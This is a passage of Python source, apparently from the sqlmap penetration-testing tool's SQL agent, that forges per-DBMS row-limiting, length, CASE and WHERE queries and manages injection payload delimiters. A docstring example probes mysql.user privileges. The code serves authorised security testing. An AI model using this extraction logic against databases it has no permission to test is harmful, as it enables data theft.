                original = query.split("SELECT ", 1)[1].split(" FROM", 1)[0]
                for part in splitFields(original):
                    if re.search(r"(?<!\w)%s(?!\w)" % re.escape(field), part):  # Note: field can be quoted (i.e. '\b' can't be used)
                        _ = query.replace("SELECT %s" % original, "SELECT %s AS z,row_number() over(%s) AS y" % (part, order), 1)
                        limitedQuery = "SELECT x.z FROM (%s)x WHERE x.y-1=%d" % (_, num)
                        break

        elif Backend.isDbms(DBMS.HSQLDB):
            index = maskNested(limitedQuery).find(" ORDER BY ")
            match = re.compile(r"ORDER BY (?:\"[^\"]+\"|[^ \"]| (?=(?:ASC|DESC)\b)|(?<=,) )+").search(limitedQuery, index) if index >= 0 else None     # Note: not the nested one
            if match:
                limitedQuery = ("%s %s" % (limitedQuery[:index], limitedQuery[match.end():].lstrip())).strip()
                limitedQuery += " %s" % match.group(0)

            if query.startswith("SELECT ") and not query.startswith("SELECT DISTINCT("):
                limitStr = queries[Backend.getIdentifiedDbms()].limit.query % (num, 1)
                limitedQuery = limitedQuery.replace("SELECT ", "SELECT %s " % limitStr, 1)
            else:
                limitStr = queries[Backend.getIdentifiedDbms()].limit.query2 % (1, num)
                limitedQuery += " %s" % limitStr

            if not match and " ORDER BY " not in limitedQuery:  # Note: nested one (e.g. in case of a derived table) already takes care of the order
                match = re.search(r"%s\s+(\w+)" % re.escape(limitStr), limitedQuery)
                if match:
                    orderBy = " ORDER BY %s" % match.group(1)

        elif Backend.isDbms(DBMS.CACHE):
            if re.search(r"(?i)\ASELECT\s+DISTINCT\b", untilFrom):
                outer = field if isinstance(field, six.string_types) else self.getFields(query)[6]
            else:
                outer, inner = self._exposeFields(untilFrom, untilFrom, field)
                outer = field if isinstance(field, six.string_types) and outer == untilFrom else outer[len("SELECT "):]
                limitedQuery = "%s %s" % (inner, fromFrom)

            if " ORDER BY " in maskNested(limitedQuery):  # Note: ORDER BY is allowed inside of a subquery only in combination with TOP
                limitedQuery = re.sub(r"(?i)\ASELECT(\s+DISTINCT\b)?(?!\s+TOP\b)", lambda match: "SELECT%s TOP ALL" % (match.group(1) or ""), limitedQuery)

            limitedQuery = queries[Backend.getIdentifiedDbms()].limit.query % (1, outer, limitedQuery, num)

        elif Backend.isDbms(DBMS.FIREBIRD):
            limitStr = queries[Backend.getIdentifiedDbms()].limit.query % (num + 1, num + 1)
            limitedQuery += " %s" % limitStr

        elif Backend.getIdentifiedDbms() in (DBMS.ORACLE, DBMS.DB2):
            if " ORDER BY " not in limitedQuery:
                limitStr = limitStr.replace(") WHERE LIMIT", " ORDER BY 1 ASC) WHERE LIMIT")
            elif " ORDER BY " in limitedQuery and "SELECT " in limitedQuery:
                limitedQuery = limitedQuery[:limitedQuery.index(" ORDER BY ")]

            if query.startswith("SELECT "):
                delimiter = queries[Backend.getIdentifiedDbms()].delimiter.query
                outer, inner = self._exposeFields(untilFrom, untilFrom.replace(delimiter, ','), field)
                limitedQuery = "%s FROM (%s,%s" % (outer, inner, limitStr)
            else:
                limitedQuery = "%s FROM (SELECT %s,%s" % (untilFrom, ','.join(f for f in field), limitStr)

            limitedQuery = safeStringFormat(limitedQuery, (fromFrom,))
            limitedQuery += "=%d" % (num + 1)

        elif Backend.isDbms(DBMS.SYBASE):   # Note: TOP is not supported inside of subqueries, hence, rows are being numbered by counting of the preceding ones
            index = maskNested(limitedQuery).find(" ORDER BY ")
            keys = splitFields(limitedQuery[index + len(" ORDER BY "):]) if index >= 0 else []
            fromFrom = limitedQuery[fromIndex + 1:index if index >= 0 else len(limitedQuery)]
            untilFrom = re.sub(r"(?i)\A(SELECT\s+)?(TOP\s+\d+\s+)?", "SELECT ", untilFrom)
            fields = splitFields(untilFrom[len("SELECT "):])
            outer, inner = self._exposeFields(untilFrom, untilFrom)
            names = splitFields(outer[len("SELECT "):])

            cast, isnull = queries[DBMS.SYBASE].cast.query, queries[DBMS.SYBASE].isnull.query
            before, same = [], ""
            for i in xrange(len(keys)):
                match = re.search(r"(?is)\A(.+?)(?:\s+(ASC|DESC))?\Z", keys[i].strip())
                key, name = match.group(1), "sqlmap_k%d" % i
                if key.isdigit() and 0 < int(key) <= len(names):
                    name = names[int(key) - 1]
                elif key in names:      # Note: also an alias, which can't be referenced inside of the very same SELECT list
                    name = key
                else:
                    inner += ",%s AS %s" % (key, name)
                first, second = "ab" if (match.group(2) or "").upper() == "DESC" else "ba"
                before.append("(%s(%s.%s<%s.%s OR (%s.%s IS NULL AND %s.%s IS NOT NULL)))" % ((same,) + (first, name, second, name) * 2))
                same += "(b.%s=a.%s OR (b.%s IS NULL AND a.%s IS NULL)) AND " % ((name,) * 4)

            first, second = ("+CHAR(1)+".join(isnull % (cast % ("%s.%s" % (alias, _))) for _ in names) for alias in "ba")
            before = " OR ".join(before + ["(%s%s<%s)" % (same, first, second)])

            inner = "(%s %s)" % (inner, fromFrom)
            limitedQuery = "SELECT %s FROM (SELECT %s FROM %s a WHERE (SELECT COUNT(*) FROM %s b WHERE %s)<=%d AND (SELECT COUNT(*) FROM %s b WHERE %s OR (%s%s=%s))>%d) x" % (names[fields.index(field)] if uniqueField and field in fields else ','.join(names), ','.join("MAX(%s) AS %s" % (cast % ("a.%s" % _), _) for _ in names), inner, inner, before, num, inner, before, same, first, second, num)

        elif Backend.isDbms(DBMS.ACCESS):   # Note: there is no paging support, hence, row is being found by the position of its (ordered) key
            prefix = re.search(r"(?i)\ASELECT\s+(DISTINCT\b\s*)?(TOP\s+\d+\s+)?", untilFrom).group(0)
            untilFrom = "SELECT %s" % untilFrom[len(prefix):]
            fields = splitFields(untilFrom[len("SELECT "):])
            outer, inner = self._exposeFields(untilFrom, untilFrom)
            names = splitFields(outer[len("SELECT "):])

            index = (zeroDepthSearch(fromFrom, " ORDER BY ") or [len(fromFrom)])[-1]
            order, columns = [], []
            for key in splitFields(fromFrom[index + len(" ORDER BY "):]):   # Note: rows have to be retrieved in the requested order
                match = re.search(r"(?is)\A\s*(.+?)(?:\s+(ASC|DESC))?\s*\Z", key)
                if match:
                    key = match.group(1)
                    if key.isdigit() and 0 < int(key) <= len(fields):
                        key = re.sub(r"(?i)\s+AS\s+\w+\Z", "", fields[int(key) - 1])
                    columns.append("%s AS qo%d" % (key, len(columns)))
                    order.append(("qo%d" % len(order), (match.group(2) or "").upper() == "DESC"))

            derived = "(%s%s,%s AS qk%s %s)" % (prefix, inner[len("SELECT "):], self.rowKey(fields), "".join(",%s" % _ for _ in columns), fromFrom if "TOP" in prefix.upper() else fromFrom[:index])
            if order:
                ordered, reverse = (','.join(["%s%s" % (name, " DESC" if desc != inverted else "") for name, desc in order] + ["qk%s" % (" DESC" if inverted else "")]) for inverted in (False, True))
                last = "SELECT MAX(qk) FROM (SELECT TOP 1 qk FROM (SELECT TOP %d * FROM (SELECT qk,%s FROM %s) ORDER BY %s) ORDER BY %s) HAVING (SELECT COUNT(*) FROM %s)>%d" % (num + 1, ','.join(_[0] for _ in order), derived, ordered, reverse, derived, num)
            else:
                last = "SELECT MAX(qk) FROM (SELECT TOP %d qk FROM %s ORDER BY qk) HAVING COUNT(*)>%d" % (num + 1, derived, num)
            limitedQuery = "SELECT TOP 1 %s FROM %s WHERE qk=(%s)" % (names[fields.index(field)] if uniqueField and field in fields else ','.join(names), derived, last)

        elif Backend.isDbms(DBMS.MSSQL):
            forgeNotIn = True
            field, uniqueField = (re.sub(r"(?i) AS \w+\Z", "", _) if isinstance(_, six.string_types) else _ for _ in (field, uniqueField))  # Note: alias (e.g. TYPE_NAME(...) AS type_name) is not allowed inside of ORDER BY and WHERE clauses

            index = maskNested(limitedQuery).find(" ORDER BY ")
            if index >= 0:
                orderBy = limitedQuery[index:]
                limitedQuery = limitedQuery[:index]

            # Note: Microsoft SQL Server 2012+ (and Azure) supports OFFSET/FETCH (row position based), while the (old) NOT IN forging is value based (i.e. collapses duplicate values)
            if (Backend.isVersionGreaterOrEqualThan("2012") or Backend.isVersionWithin(("Azure",))) and not re.search(r"(?i)\A(SELECT\s+)?(TOP|DISTINCT)\b", limitedQuery):
                limitedQuery = "%s%s OFFSET %d ROWS FETCH NEXT 1 ROWS ONLY" % (limitedQuery, orderBy or " ORDER BY %s" % (uniqueField or '1'), num)
                return limitedQuery

            notDistincts = re.findall(r"DISTINCT[\(\s+](.+?)\)*\s+", limitedQuery, re.I)

            for notDistinct in notDistincts:
                limitedQuery = limitedQuery.replace("DISTINCT(%s)" % notDistinct, notDistinct)
                limitedQuery = limitedQuery.replace("DISTINCT %s" % notDistinct, notDistinct)

            if limitedQuery.startswith("SELECT TOP ") or limitedQuery.startswith("TOP "):
                topNums = re.search(queries[Backend.getIdentifiedDbms()].limitregexp.query, limitedQuery, re.I)

                if topNums:
                    topNums = topNums.groups()
                    quantityTopNums = topNums[0]
                    limitedQuery = limitedQuery.replace("TOP %s" % quantityTopNums, "TOP 1", 1)
                    startTopNums = topNums[1]
                    limitedQuery = limitedQuery.replace(" (SELECT TOP %s" % startTopNums, " (SELECT TOP %d" % num)
                    forgeNotIn = False
                else:
                    limitedQuery = re.sub(r"\bTOP\s+\d+\s*", "", limitedQuery, flags=re.I)

            if forgeNotIn:
                limitedQuery = limitedQuery.replace("SELECT ", (limitStr % 1), 1)

                if " ORDER BY " not in fromFrom:
                    # Reference: https://web.archive.org/web/20150218053955/http://vorg.ca/626-the-MS-SQL-equivalent-to-MySQLs-limit-command
                    if " WHERE " in limitedQuery:
                        limitedQuery = "%s AND %s " % (limitedQuery, self.nullAndCastField(uniqueField or field))
                    else:
                        limitedQuery = "%s WHERE %s " % (limitedQuery, self.nullAndCastField(uniqueField or field))

                    limitedQuery += "NOT IN (%s" % (limitStr % num)
                    limitedQuery += "%s %s ORDER BY %s) ORDER BY %s" % (self.nullAndCastField(uniqueField or field), fromFrom, uniqueField or '1', uniqueField or '1')
                else:
                    match = re.search(r" ORDER BY (\w+)\Z", query)
                    field = match.group(1) if match else field

                    if " WHERE " in limitedQuery:
                        limitedQuery = "%s AND %s " % (limitedQuery, field)
                    else:
                        limitedQuery = "%s WHERE %s " % (limitedQuery, field)

                    limitedQuery += "NOT IN (%s" % (limitStr % num)
                    limitedQuery += "%s %s)" % (field, fromFrom)

        if orderBy:
            limitedQuery += orderBy

        return limitedQuery

    def replaceField(self, expression, field, value):
        """
        Returns expression having the (first) field replaced with a given value, regardless of parts of other words (e.g. MAX) with the same content

        >>> agent.replaceField("SELECT MAX(A) FROM t", "A", "CHR(A)")
        'SELECT MAX(CHR(A)) FROM t'
        >>> agent.replaceField("SELECT E FROM t", "E", "COUNT(*)")
        'SELECT COUNT(*) FROM t'
        """

        match = re.search(r"(?<![\w$])%s(?![\w$])" % re.escape(field), expression)
        return "%s%s%s" % (expression[:match.start()], value, expression[match.end():]) if match else expression.replace(field, value, 1)

    def deriveTables(self, expression):
        """
        Replaces tables (from kb.derivedTables) with derived ones, as MySQL refuses to read (directly) from the table being changed by the vulnerable statement (e.g. UPDATE)

        >>> kb.derivedTables = {"`db`.users": True}
        >>> agent.deriveTables("SELECT id FROM `db`.users WHERE id>1")
        'SELECT id FROM (SELECT * FROM `db`.users HAVING 1)users WHERE id>1'
        >>> kb.derivedTables = {}
        """

        def _(match):
            table = match.group("table")
            return "FROM (SELECT * FROM %s HAVING 1)%s" % (table, match.group("name")) if kb.derivedTables.get(table) else match.group(0)

        return re.sub(DERIVABLE_TABLE_REGEX, _, expression) if kb.derivedTables else expression

    def replaceFields(self, expression, fields, field):
        """
        Replaces fields of a (limited) query with a single one

        >>> agent.replaceFields("SELECT a,b FROM (SELECT a,b FROM c) x", "a,b", "b")
        'SELECT b FROM (SELECT a,b FROM c) x'
        >>> agent.replaceFields("SELECT x.z FROM (SELECT b AS z FROM (SELECT UPPER(c) AS a,b FROM c) x) x", "a,b", "b")
        'SELECT x.z FROM (SELECT b AS z FROM (SELECT UPPER(c) AS a,b FROM c) x) x'
        """

        index = (zeroDepthSearch(expression, " FROM ") or [None])[0]

        if fields in expression[:index]:    # Note: otherwise, field is already chosen by the limitQuery() (e.g. MonetDB)
            expression = self.replaceField(expression, fields, field)

        return expression

    def forgeQueryOutputLength(self, expression):
        lengthQuery = queries[Backend.getIdentifiedDbms()].length.query
        select = re.search(r"\ASELECT\s+", expression, re.I)
        selectFrom = re.search(r"\ASELECT\s+(.+)\s+FROM\s+(.+)", expression, re.I)
        selectTopExpr = re.search(r"\ASELECT\s+TOP\s+[\d]+\s+(.+?)\s+FROM", expression, re.I)
        selectMinMaxExpr = re.search(r"\ASELECT\s+(MIN|MAX)\(.+?\)\s+FROM", expression, re.I)

        _, _, _, _, _, _, fieldsStr, _ = self.getFields(expression)

        if Backend.getIdentifiedDbms() in (DBMS.MCKOI,) and selectFrom:
            lengthExpr = "SELECT %s FROM %s" % (lengthQuery % selectFrom.group(1), selectFrom.group(2))
        elif (selectTopExpr or selectMinMaxExpr) and not Backend.isDbms(DBMS.ACCESS):   # Note: result of a subquery is being trimmed to 255 characters there
            lengthExpr = lengthQuery % ("(%s)" % expression)
        elif select:
            # Note: LENGTH() of a (non-casted) number on SAP MaxDB is the length of its internal representation
            lengthExpr = self.replaceField(expression, fieldsStr, lengthQuery % (queries[DBMS.MAXDB].cast.query % fieldsStr if Backend.isDbms(DBMS.MAXDB) else fieldsStr))
        else:
            lengthExpr = lengthQuery % expression

        return unescaper.escape(lengthExpr)

    def forgeCaseStatement(self, expression):
        """
        Take in input a query string and return its CASE statement query
        string.

        Example:

        Input:  (SELECT super_priv FROM mysql.user WHERE user=(SUBSTRING_INDEX(CURRENT_USER(), '@', 1)) LIMIT 0, 1)='Y'
        Output: SELECT (CASE WHEN ((SELECT super_priv FROM mysql.user WHERE user=(SUBSTRING_INDEX(CURRENT_USER(), '@', 1)) LIMIT 0, 1)='Y') THEN 1 ELSE 0 END)

        @param expression: expression to be processed
        @type num: C{str}

        @return: processed expression
        @rtype: C{str}
        """

        caseExpression = expression

        if Backend.getIdentifiedDbms() is not None:
            caseExpression = queries[Backend.getIdentifiedDbms()].case.query % expression

            if "(IIF" not in caseExpression and Backend.getIdentifiedDbms() in FROM_DUMMY_TABLE and not caseExpression.upper().endswith(FROM_DUMMY_TABLE[Backend.getIdentifiedDbms()]):
                caseExpression += FROM_DUMMY_TABLE[Backend.getIdentifiedDbms()]

        return caseExpression

    def addPayloadDelimiters(self, value):
        """
        Adds payload delimiters around the input string
        """

        return "%s%s%s" % (PAYLOAD_DELIMITER, value, PAYLOAD_DELIMITER) if value else value

    def removePayloadDelimiters(self, value):
        """
        Removes payload delimiters from inside the input string

        >>> agent.removePayloadDelimiters(agent.addPayloadDelimiters("1 AND 1=1")) == "1 AND 1=1"
        True
        """

        return value.replace(PAYLOAD_DELIMITER, "") if value else value

    def extractPayload(self, value):
        """
        Extracts payload from inside of the input string

        >>> agent.extractPayload("prefix" + agent.addPayloadDelimiters("1 AND 1=1") + "suffix") == "1 AND 1=1"
        True
        """

        _ = re.escape(PAYLOAD_DELIMITER)
        return extractRegexResult(r"(?s)%s(?P<result>.*?)%s" % (_, _), value)

    def replacePayload(self, value, payload):
        """
        Replaces payload inside the input string with a given payload
        """

        _ = re.escape(PAYLOAD_DELIMITER)
        return re.sub(r"(?s)(%s.*?%s)" % (_, _), ("%s%s%s" % (PAYLOAD_DELIMITER, getUnicode(payload), PAYLOAD_DELIMITER)).replace("\\", r"\\"), value) if value else value

    def runAsDBMSUser(self, query):
        if conf.dbmsCred and "Ad Hoc Distributed Queries" not in query:
            query = getSQLSnippet(DBMS.MSSQL, "run_statement_as_user", USER=conf.dbmsUsername, PASSWORD=(conf.dbmsPassword or "").replace("'", "''"), STATEMENT=query.replace("'", "''"))

        return query

    def whereQuery(self, query):
        if conf.dumpWhere and query:
            condition = conf.dumpWhere

            # Note: result can be chained with other conditions (e.g. pivot's "WHERE id>'3' AND ...")
            if re.search(r"(?i)\bX?OR\b|\|\|", condition):
                match = re.search(r"(?i)\s+(?:ORDER\s+BY|LIMIT)\s", maskNested(condition))
                index = match.start() if match else len(condition)
                condition = "(%s)%s" % (condition[:index], condition[index:])

            if Backend.isDbms(DBMS.ORACLE) and re.search(r"qq ORDER BY \w+\)", query, re.I) is not None:
                prefix, suffix = re.sub(r"(?i)(qq)( ORDER BY \w+\))", lambda match: "%s WHERE %s%s" % (match.group(1), condition, match.group(2)), query), ""
            else:
                # Note: require a genuine trailing clause (ORDER BY / LIMIT word-bounded), so a
                # column/identifier merely starting with "order"/"limit" (e.g. order_id) is not
                # mistaken for the suffix and the WHERE is not spliced into the wrong place
                match = re.search(r" (ORDER\s+BY\b|LIMIT\b(?!.*\sFROM\s)).+", query, re.I)  # Note: LIMIT can also come before the fields (e.g. 'SELECT SKIP 1 LIMIT 1 name FROM users')
                if match:
                    suffix = match.group(0)
                    prefix = query[:-len(suffix)]
                else:
                    prefix, suffix = query, ""

            nestedRegex = r"(?i)(\bFROM\s[^()]*(?<![\w$])%s)\)" % re.escape(conf.tbl or "")     # Note: column can have the same name (e.g. 'SELECT MIN(email) FROM email')
            if conf.tbl and re.search(nestedRegex, prefix):
                prefix = re.sub(nestedRegex, lambda match: "%s WHERE %s)" % (match.group(1), condition), prefix)
            elif re.search(r"(?i)\bWHERE\b", prefix):
                prefix += " AND %s" % condition
            else:
                prefix += " WHERE %s" % condition

            query = prefix
            if suffix:
                if all(re.search(r"ORDER BY", _, re.I) is not None for _ in (query, suffix)):
                    suffix = extractRegexResult(r"(?i)(?P<result>\s+(LIMIT|OFFSET|ROWS)\s+\d.*)", suffix) or ""  # Note: user's own ordering is used, while the paging has to stay
                query += suffix

        return query

# SQL agent
agent = Agent()
